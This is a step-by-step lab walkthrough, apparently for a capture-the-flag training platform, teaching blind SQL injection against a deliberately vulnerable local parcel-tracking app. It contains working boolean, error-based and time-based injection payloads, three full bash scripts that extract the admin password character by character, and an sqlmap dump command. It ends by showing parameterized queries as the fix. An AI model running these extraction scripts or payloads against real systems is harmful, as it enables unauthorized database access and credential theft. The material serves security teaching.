# Lab 04 — Blind SQL Injection · Beginner's Walkthrough

In Lab 03 the database *handed you* the secret in the response. Here it never does. The
app only ever tells you **yes or no** — was there a matching shipment? We'll turn that
tiny yes/no signal into a way to read the admin password one letter at a time. That's
**blind** SQL injection. No prior SQL needed; if you've done Lab 03 you're ahead.

---

## 1. Background: "blind" means no data comes back

The site is a parcel tracker, **TrackPoint**. You type a tracking code and it looks it
up in the database:

```sql
SELECT code, status, hub FROM shipments WHERE code = 'TP-DEMO-1000'
```

Read it as: *"find the shipment whose code is TP-DEMO-1000."* If a row matches, the page
says **Shipment found** and shows a status. If nothing matches, it says **No shipment
found**. The `'TP-DEMO-1000'` part is **your input**, glued into the sentence — same bug
as Lab 03.

But notice: this query only ever returns *shipment* columns. There is **no place for the
admin password to ride out** in the response (no UNION target you care about is shown).
All you get back is, effectively, one bit: **found / not-found**. Extracting a secret
through a one-bit-at-a-time signal like that is called a **blind** injection, and the
signal is called an **oracle** — something you can ask true/false questions.

**Our goal (all levels):** the hidden `users` table has `admin`, whose **password is the
flag**. We can't *see* it — we'll *deduce* it, character by character.

> **Flag** = the `FLAG{...}` string you submit in ZAP-LABS to score.

---

## 2. The key idea: turn "found / not found" into true / false

Watch what these two inputs do to the query:

| You type | Query becomes | Rows? | Page says |
|---|---|---|---|
| `zzz' OR 1=1-- -` | `... WHERE code='zzz' OR 1=1--` | **all of them** | found |
| `zzz' OR 1=2-- -` | `... WHERE code='zzz' OR 1=2--` | none | not found |

- `zzz'` — `zzz` isn't a real code, and the `'` ends the app's text.
- `OR 1=1` — an always-**true** condition. `code='zzz'` is false, but *false OR true = true*,
  so **every** row matches → "found".
- `OR 1=2` — always-**false** → still nothing matches → "not found".
- `-- -` — a SQL comment; it deletes the leftover `'` the app adds, avoiding a syntax error.

So **the page's found/not-found is a readout of whatever condition we put after `OR`.**
Now replace `1=1` with a *question about the password* and the page answers it.

### Reading one character with a yes/no question

SQL can slice a string and get a character's numeric code:

```sql
ascii( substr( (SELECT password FROM users WHERE username='admin'), 1, 1 ) )
```

- `substr(text, 1, 1)` → the **1st character** of the password.
- `ascii(...)` → that character's number (e.g. `F` = 70, `L` = 76, `{` = 123).

We never learn the number directly (that would need data back). Instead we play a
**higher/lower** game, exactly like guessing a number 1–100:

```
' OR ascii(substr((SELECT password FROM users WHERE username='admin'),1,1)) > 77 -- -
```

If the page says **found**, the 1st character's code is **> 77**. If **not found**, it's
**≤ 77**. Ask about `> 64`, `> 96`, … each answer halves the range (a **binary search**),
so ~7 questions pin down one character. Then move to character 2 (`substr(...,2,1)`),
character 3, and so on until you hit `}` — the end of the flag.

That's the whole attack. Every level below is the *same idea*; only **which signal you
read** changes, because each level hides the previous signal.

---

## 3. Set up

1. Launch the **Blind SQL Injection** lab, note the port, click **open target ↗**. It's
   the TrackPoint parcel tracker.
2. Replace `PORT` below. Terminal steps use `curl`; `-G --data-urlencode` URL-encodes the
   payload so quotes and spaces travel safely in the URL.
3. **Browser tip:** type a code, then open the **Response inspector** panel under the
   result. It shows the three side channels an attacker reads — **HTTP** status,
   response **time**, and the raw body / `found` flag. Watch those change as you tune a
   payload; that panel *is* the oracle.
4. First, get your bearings — look up the sample code so you know what "found" looks like:
   ```bash
   BASE=http://localhost:PORT
   curl -s "$BASE/api/track?code=TP-DEMO-1000"      # -> {"ok":true,"found":true,"status":"In transit",...}
   ```

The lookup is `GET /api/track?code=<your text>`.

---

## 4. Low level — the response text is the oracle (boolean-based)

Nothing is hidden: the body literally says `found:true` or `found:false`. Confirm the
oracle flips:

```bash
curl -s -G --data-urlencode "code=zzz' OR 1=1-- -" "$BASE/api/track"   # -> "found":true
curl -s -G --data-urlencode "code=zzz' OR 1=2-- -" "$BASE/api/track"   # -> "found":false
```

Now ask about the password. Is the 1st character's code greater than 77?

```bash
curl -s -G --data-urlencode \
  "code=zzz' OR ascii(substr((SELECT password FROM users WHERE username='admin'),1,1))>77-- -" \
  "$BASE/api/track"
# "found":true  -> code > 77 ;  "found":false -> code <= 77
```

Doing ~7 of those per character by hand is tedious, so **script the binary search**. Paste
this whole block into a terminal (bash):

```bash
BASE=http://localhost:PORT
flag=""; n=1
while [ $n -le 80 ]; do
  lo=32; hi=126
  while [ $lo -lt $hi ]; do
    mid=$(( (lo+hi)/2 ))
    cond="ascii(substr((SELECT password FROM users WHERE username='admin'),$n,1)) > $mid"
    body=$(curl -s -G --data-urlencode "code=zzz' OR ($cond)-- -" "$BASE/api/track")
    if echo "$body" | grep -q '"found":true'; then lo=$((mid+1)); else hi=$mid; fi
  done
  [ $lo -le 32 ] && break
  flag="$flag$(printf "\\$(printf '%03o' "$lo")")"
  echo "so far: $flag"
  [ $lo -eq 125 ] && break        # reached '}'
  n=$((n+1))
done
echo "FLAG = $flag"
```

**What just happened:** each inner loop is a higher/lower game that finds one character's
number; `printf` turns the number back into a letter; the outer loop walks position by
position until it reads the closing `}`. You just read a secret the server never sent.

**Browser way:** type `zzz' OR ...>77-- -` payloads into the tracking box and read
**found: true/false** in the inspector. Great for *understanding* the oracle; use the
script (or sqlmap, §7) to actually dump all ~28 characters.

---

## 5. Medium level — text hidden, but errors leak (error-based)

The site "fixed" it by **removing the tell-tale text**: now every lookup returns the same
neutral message — *"If a matching shipment exists, tracking details have been sent…"* —
whether or not a row matched. Your `found:true/false` oracle is **gone**:

```bash
curl -s -G --data-urlencode "code=zzz' OR 1=1-- -" "$BASE/api/track"   # same neutral message
curl -s -G --data-urlencode "code=zzz' OR 1=2-- -" "$BASE/api/track"   # ...identical. no signal.
```

But they only hid the *content* — the SQL still runs, and if it **crashes**, the server
answers **HTTP 500** instead of 200. So we make the database **crash on purpose, but only
when our guess is true.** The classic trick is a conditional divide-by-zero:

```sql
CASE WHEN (<our question>) THEN 1/(SELECT 0) ELSE 0 END
```

- If the question is **true** → it evaluates `1/(SELECT 0)` → *division by zero* → the
  query errors → **HTTP 500**.
- If **false** → it returns `0`, no error → **HTTP 200**.

> Why `1/(SELECT 0)` and not just `1/0`? PostgreSQL simplifies **constant** expressions
> while planning the query — so a bare `1/0` blows up *every* time, even inside a `CASE`
> arm that's never taken. Dividing by a tiny sub-query `(SELECT 0)` isn't a constant, so
> the crash only happens at run time, *only* when our guess is true. That's what makes it
> a usable oracle.

So now the **status code** is the oracle. Check it (`-w '%{http_code}'` prints the code):

```bash
curl -s -o /dev/null -w '%{http_code}\n' -G \
  --data-urlencode "code=zzz' OR (CASE WHEN (1=1) THEN 1/(SELECT 0) ELSE 0 END)=1-- -" "$BASE/api/track"  # 500
curl -s -o /dev/null -w '%{http_code}\n' -G \
  --data-urlencode "code=zzz' OR (CASE WHEN (1=2) THEN 1/(SELECT 0) ELSE 0 END)=1-- -" "$BASE/api/track"  # 200
```

Same extraction script as low, with two edits: the condition wraps in the CASE, and the
test is "did we get a 500?" instead of "found:true":

```bash
BASE=http://localhost:PORT
flag=""; n=1
while [ $n -le 80 ]; do
  lo=32; hi=126
  while [ $lo -lt $hi ]; do
    mid=$(( (lo+hi)/2 ))
    q="ascii(substr((SELECT password FROM users WHERE username='admin'),$n,1)) > $mid"
    payload="zzz' OR (CASE WHEN ($q) THEN 1/(SELECT 0) ELSE 0 END)=1-- -"
    code=$(curl -s -o /dev/null -w '%{http_code}' -G --data-urlencode "code=$payload" "$BASE/api/track")
    if [ "$code" = "500" ]; then lo=$((mid+1)); else hi=$mid; fi
  done
  [ $lo -le 32 ] && break
  flag="$flag$(printf "\\$(printf '%03o' "$lo")")"; echo "so far: $flag"
  [ $lo -eq 125 ] && break
  n=$((n+1))
done
echo "FLAG = $flag"
```

**Lesson:** hiding the *result text* is **not** a fix. As long as user input reaches the
query, a difference leaks *somewhere* — here, in error handling. You changed which
channel you read; the vulnerability is untouched.

---

## 6. High level — silent, but timing leaks (time-based)

Now the app is really quiet: the text is neutral **and** database errors are caught, so
every request returns the same generic **200**. Content oracle: dead. Error oracle: dead.

```bash
curl -s -o /dev/null -w '%{http_code}\n' -G \
  --data-urlencode "code=zzz' OR (CASE WHEN (1=1) THEN 1/(SELECT 0) ELSE 0 END)=1-- -" "$BASE/api/track"  # 200, always
```

One thing the server can't fully hide is **how long it takes to answer**. PostgreSQL has
`pg_sleep(seconds)`, which just waits. We make it wait **only when our guess is true**:

```sql
CASE WHEN (<our question>) THEN (SELECT 1 FROM pg_sleep(0.5)) ELSE 1 END
```

- Guess **true** → runs `pg_sleep(0.5)` → the response takes **~0.5 s longer**.
- Guess **false** → no sleep → answers immediately.

So now **the clock is the oracle.** Compare (`-w '%{time_total}'` prints seconds):

```bash
curl -s -o /dev/null -w 'true?  %{time_total}s\n' -G \
  --data-urlencode "code=zzz' OR (CASE WHEN (1=1) THEN (SELECT 1 FROM pg_sleep(0.5)) ELSE 1 END)=1-- -" "$BASE/api/track"  # ~0.5s
curl -s -o /dev/null -w 'false? %{time_total}s\n' -G \
  --data-urlencode "code=zzz' OR (CASE WHEN (1=2) THEN (SELECT 1 FROM pg_sleep(0.5)) ELSE 1 END)=1-- -" "$BASE/api/track"  # ~0.0s
```

Extraction script — identical shape, oracle = "was the response slow?" (threshold 0.4 s):

```bash
BASE=http://localhost:PORT
flag=""; n=1
while [ $n -le 80 ]; do
  lo=32; hi=126
  while [ $lo -lt $hi ]; do
    mid=$(( (lo+hi)/2 ))
    q="ascii(substr((SELECT password FROM users WHERE username='admin'),$n,1)) > $mid"
    payload="zzz' OR (CASE WHEN ($q) THEN (SELECT 1 FROM pg_sleep(0.5)) ELSE 1 END)=1-- -"
    t=$(curl -s -o /dev/null -w '%{time_total}' -G --data-urlencode "code=$payload" "$BASE/api/track")
    if awk -v t="$t" 'BEGIN{exit !(t+0>=0.4)}'; then lo=$((mid+1)); else hi=$mid; fi
  done
  [ $lo -le 32 ] && break
  flag="$flag$(printf "\\$(printf '%03o' "$lo")")"; echo "so far: $flag"
  [ $lo -eq 125 ] && break
  n=$((n+1))
done
echo "FLAG = $flag"
```

Time-based is slower (you pay ~0.5 s for every *true* answer) but it works when the app
gives you **absolutely nothing else** — which is why it's the technique of last resort,
and the one sqlmap falls back to automatically.

**Lesson:** you can normalize the body and swallow every error and the injection is *still
there*. Side channels are hard to fully close by hiding — the only real fix is to stop the
injection at the source (next section).

### The pro way: let sqlmap do all of this

Manually binary-searching ~28 characters over three techniques is exactly what `sqlmap`
automates. Because this lab runs a **real** PostgreSQL, sqlmap detects the blind injection
and dumps the table for you:

```bash
sqlmap -u "$BASE/api/track?code=TP-DEMO-1000" -p code --dbms postgresql \
  --technique=BT --dump -T users -C username,password --batch
```

`--technique=BT` = **B**oolean + **T**ime-based (add `E` for error-based). It prints the
`users` table, admin password included — the flag. This one command works on low, medium,
and high; only *which* technique it lands on changes.

---

## 7. Impossible level — the real fix (no flag)

Here the lookup uses a **parameterized query** (prepared statement):

```sql
SELECT code, status, hub FROM shipments WHERE code = $1     -- and $1 = your text, kept apart
```

Your input is sent to the database **separately** from the query and treated as **pure
data** — never as SQL. So `zzz' OR ...` is just a weird tracking code that matches
nothing. Try any payload from above: `found` is always honest, the status is always 200,
the timing never moves. There is **no oracle** — boolean, error, *or* time — so nothing to
extract, **no flag**. Study-only.

Notice what did **not** work as a fix: hiding the text (medium) and swallowing errors
(high) both still leaked. Only refusing to mix data into code actually closes it.

**The fix this demonstrates:** use **parameterized queries / prepared statements
everywhere**. Don't rely on hiding results, generic error pages, or WAF rules to paper
over string-concatenated SQL — those just push the attacker to the next side channel.

---

## 8. Recap / glossary

- **Blind SQL injection** — injection where the query's data never comes back; you infer
  the secret from an indirect **yes/no** signal instead.
- **Oracle** — any observable that answers a true/false question: response **text**
  (low), an **error / HTTP 500** (medium), or **response time** (high).
- **`substr(text, n, 1)`** — the n-th character of a string.
- **`ascii(char)`** — that character's number, so you can compare it with `>`.
- **Binary search (higher/lower)** — halving the range with each question; ~7 questions
  find one character out of the printable range.
- **`CASE WHEN (…) THEN … ELSE … END`** — SQL "if"; used to fire an error or a sleep
  *only when your guess is true*.
- **`pg_sleep(seconds)`** — PostgreSQL delay; turns a true/false answer into slow/fast.
- **`-- -`** — a SQL comment that discards the rest of the app's query.
- **Parameterized query / prepared statement** — sends SQL and data separately; the real
  defense.
- **sqlmap** — automates all of the above (`--technique=BT` / `BET`).

**Scoring:** submit each level's `FLAG{...}` in ZAP-LABS; low + medium + high complete the
lab. Impossible is study-only.
